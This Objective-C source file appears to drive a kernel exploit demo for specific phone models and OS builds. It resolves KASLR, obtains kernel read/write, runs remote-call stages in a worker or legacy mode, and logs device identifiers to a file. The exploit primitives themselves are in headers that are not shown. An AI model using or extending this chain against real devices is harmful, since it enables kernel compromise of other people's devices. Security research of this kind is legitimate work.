#import "bridging_header.h"
#import "bulk_session_lease.h"
#import "demo_target.h"
#import "remotecall/duo_milestone.h"
#import "remotecall/duo_worker_io.h"
#import "krw.h"
#import "rc_compat.h"
#import "remotecall.h"

#import <sys/sysctl.h>

static NSString *DemoSysctlString(const char *name)
{
    size_t size = 0;
    if (sysctlbyname(name, NULL, &size, NULL, 0) != 0 || size == 0)
        return @"?";
    NSMutableData *data = [NSMutableData dataWithLength:size];
    if (sysctlbyname(name, data.mutableBytes, &size, NULL, 0) != 0)
        return @"?";
    return [NSString stringWithUTF8String:data.bytes] ?: @"?";
}

static NSString *DemoAppVersion(void)
{
    NSDictionary *info = NSBundle.mainBundle.infoDictionary;
    return [NSString stringWithFormat:@"%@ (%@)",
        info[@"CFBundleShortVersionString"] ?: @"?",
        info[@"CFBundleVersion"] ?: @"?"];
}

static void DemoLog(NSString *line)
{
    NSString *full = [NSString stringWithFormat:@"[%@] %@",
        RCDuoLogPrefix(), line];
    NSLog(@"[Demo] %@", full);
    static NSFileHandle *handle;
    static dispatch_once_t once;
    dispatch_once(&once, ^{
        NSString *path = [NSHomeDirectory()
            stringByAppendingPathComponent:@"Documents/Demo.log"];
        [NSFileManager.defaultManager createFileAtPath:path
                                              contents:nil
                                            attributes:nil];
        handle = [NSFileHandle fileHandleForWritingAtPath:path];
        [handle seekToEndOfFile];
    });

    NSData *data = [[full stringByAppendingString:@"\n"]
        dataUsingEncoding:NSUTF8StringEncoding];
    @synchronized (handle) {
        @try {
            [handle writeData:data];
            [handle synchronizeFile];
        } @catch (__unused NSException *exception) {
        }
    }
}

static void ReportRemoteCallStage(void (^report)(DemoPhase), NSInteger stage)
{
    switch (stage) {
        case 0: report(DemoPhaseFind); break;
        case 1: report(DemoPhaseRemoteCall); break;
        case 2: report(DemoPhaseRemoteCall2); break;
        case 3: report(DemoPhaseRemoteCall3); break;
        default: break;
    }
}

static BOOL RunDuo(void (^report)(DemoPhase))
{
    DemoLog(@"DUO WORKER prepare begin");
    RCDuoWorkerIOPrepareLocalToken();
    dispatch_async(dispatch_get_global_queue(QOS_CLASS_USER_INITIATED, 0), ^{
        RCDuoWorkerIOServer();
    });
    DemoLog(@"DUO WORKER server thread started");

    RCDuoWorkerIO io = {.fd = -1};
    NSError *connectError = nil;
    BOOL connected = RCDuoWorkerIOConnect(&io, NULL, &connectError);
    DemoLog([NSString stringWithFormat:
        @"DUO WORKER connect=%d fd=%d error=%@",
        connected, io.fd,
        connectError.localizedDescription ?: @"none"]);
    NSError *attachError = nil;
    BOOL attached = connected &&
        krw_duo_attach_worker_io(&io, &attachError);
    DemoLog([NSString stringWithFormat:
        @"DUO WORKER attach=%d error=%@",
        attached, attachError.localizedDescription ?: @"none"]);
    NSError *remoteError = nil;
    BOOL passed = NO;
    if (attached) {
        DemoLog(@"DUO WORKER remote_call begin");
        passed = krw_duo_remote_call(^(NSInteger stage) {
            ReportRemoteCallStage(report, stage);
        }, ^(NSString *line) {
            DemoLog(line);
        }, &remoteError);
        DemoLog([NSString stringWithFormat:
            @"DUO WORKER remote_call result=%d error=%@",
            passed, remoteError.localizedDescription ?: @"none"]);
    }
    NSError *error = attachError ?: connectError ?: remoteError;

    if (attached) {
        krw_duo_detach_worker_io();
        DemoLog(@"DUO WORKER detached");
    }
    if (io.fd >= 0 && !krw_duo_worker_io_quarantined()) {
        NSError *quiesceError = nil;
        BOOL quiesced = RCDuoWorkerIOQuiesce(&io, &quiesceError);
        DemoLog([NSString stringWithFormat:
            @"DUO WORKER quiesce=%d error=%@",
            quiesced, quiesceError.localizedDescription ?: @"none"]);
        RCDuoWorkerIOClose(&io);
        DemoLog(@"DUO WORKER io closed");
    }
    if (!passed) {
        DemoLog([NSString stringWithFormat:@"Duo RemoteCall failed: %@",
            error.localizedDescription ?: @"unknown error"]);
    }
    return passed;
}

static BOOL RunLegacy(KRWInfo info, RCDemoTarget target,
                      void (^report)(DemoPhase))
{
    if (!rc_compat_init(info.kernelSlide, target)) {
        DemoLog([NSString stringWithFormat:
            @"legacy RemoteCall constants unavailable for target %lu",
            (unsigned long)target]);
        return NO;
    }

    NSString *error = nil;
    if (!RCBulkSessionBegin(&error)) {
        DemoLog([NSString stringWithFormat:
            @"bulk session begin failed; reboot before retrying: %@", error]);
        return NO;
    }

    int status = rc_run(^(NSInteger stage) {
        ReportRemoteCallStage(report, stage);
    });

    NSString *endError = nil;
    if (!RCBulkSessionEnd(&endError)) {
        DemoLog([NSString stringWithFormat:
            @"bulk session end failed; reboot before retrying: %@", endError]);
        return NO;
    }
    if (status != 0) {
        DemoLog([NSString stringWithFormat:@"RemoteCall failed: %d", status]);
        return NO;
    }
    return YES;
}

void RemoteCallRun(void (^phase)(DemoPhase))
{
    void (^report)(DemoPhase) = [phase copy];
    dispatch_async(dispatch_get_global_queue(QOS_CLASS_USER_INITIATED, 0), ^{
        NSString *machine = nil;
        NSString *build = nil;
        RCDemoTarget target = RCDemoCurrentTarget(&machine, &build);
        NSArray<NSString *> *arguments = NSProcessInfo.processInfo.arguments;
        DemoLog([NSString stringWithFormat:
            @"RUN BEGIN pid=%d machine=%@ build=%@ board=%@ boot=%@ target=%lu app=%@ os=%@ args=%@",
            (int)NSProcessInfo.processInfo.processIdentifier,
            machine ?: @"?", build ?: @"?",
            DemoSysctlString("hw.target"),
            DemoSysctlString("kern.bootsessionuuid"),
            (unsigned long)target, DemoAppVersion(),
            NSProcessInfo.processInfo.operatingSystemVersionString ?: @"?",
            [arguments componentsJoinedByString:@" "]]);
        if (target == RCDemoTargetUnsupported) {
            DemoLog([NSString stringWithFormat:@"unsupported target %@/%@",
                machine, build]);
            DemoLog(@"RUN END result=FAIL reason=unsupported-target");
            report(DemoPhaseFailed);
            return;
        }

        BOOL legacyTarget = target == RCDemoTargetLegacy24B156 ||
            target == RCDemoTargetLegacy24B119;
        if (legacyTarget) {
            NSString *error = nil;
            if (!RCBulkSessionAdmit(&error)) {
                DemoLog(error);
                DemoLog(@"RUN END result=FAIL reason=legacy-bulk-admit");
                report(DemoPhaseFailed);
                return;
            }
        }

        report(DemoPhaseKASLR);
        int status = krw_init(^(NSString *line) {
            DemoLog(line);
            if ([line containsString:@"KASLR RESOLVED"] ||
                [line containsString:@"KASLR CACHE HIT"]) {
                report(DemoPhaseExploit);
            }
        });
        if (status != KRWStatusOK) {
            DemoLog([NSString stringWithFormat:@"krw_init failed: %@",
                krw_last_error()]);
            DemoLog([NSString stringWithFormat:
                @"RUN END result=FAIL reason=krw-init error=%@",
                krw_last_error() ?: @"unknown"]);
            report(DemoPhaseFailed);
            return;
        }

        KRWInfo info = krw_info();
        DemoLog([NSString stringWithFormat:@"krw ready slide=%#llx base=%#llx",
            info.kernelSlide, info.kernelBase]);

        BOOL x1RemoteCall = target == RCDemoTargetDuo24A94425 ||
            target == RCDemoTargetX1Phone24A446 ||
            target == RCDemoTargetDuo24B91034 ||
            target == RCDemoTargetX1PhoneProMax24A446 ||
            target == RCDemoTargetDuo24B156H18 ||
            target == RCDemoTargetDuo24B156H18_3 ||
            target == RCDemoTargetX1Phone24A437 ||
            target == RCDemoTargetX1PhoneAir24A446 ||
            target == RCDemoTargetDuo24B156Air;
        BOOL passed = x1RemoteCall ? RunDuo(report) :
            RunLegacy(info, target, report);
        DemoLog([NSString stringWithFormat:
            @"RUN END result=%@ path=%@",
            passed ? @"PASS" : @"FAIL",
            x1RemoteCall ? @"duo-remotecall" : @"legacy"]);
        report(passed ? DemoPhaseDone : DemoPhaseFailed);
    });
}
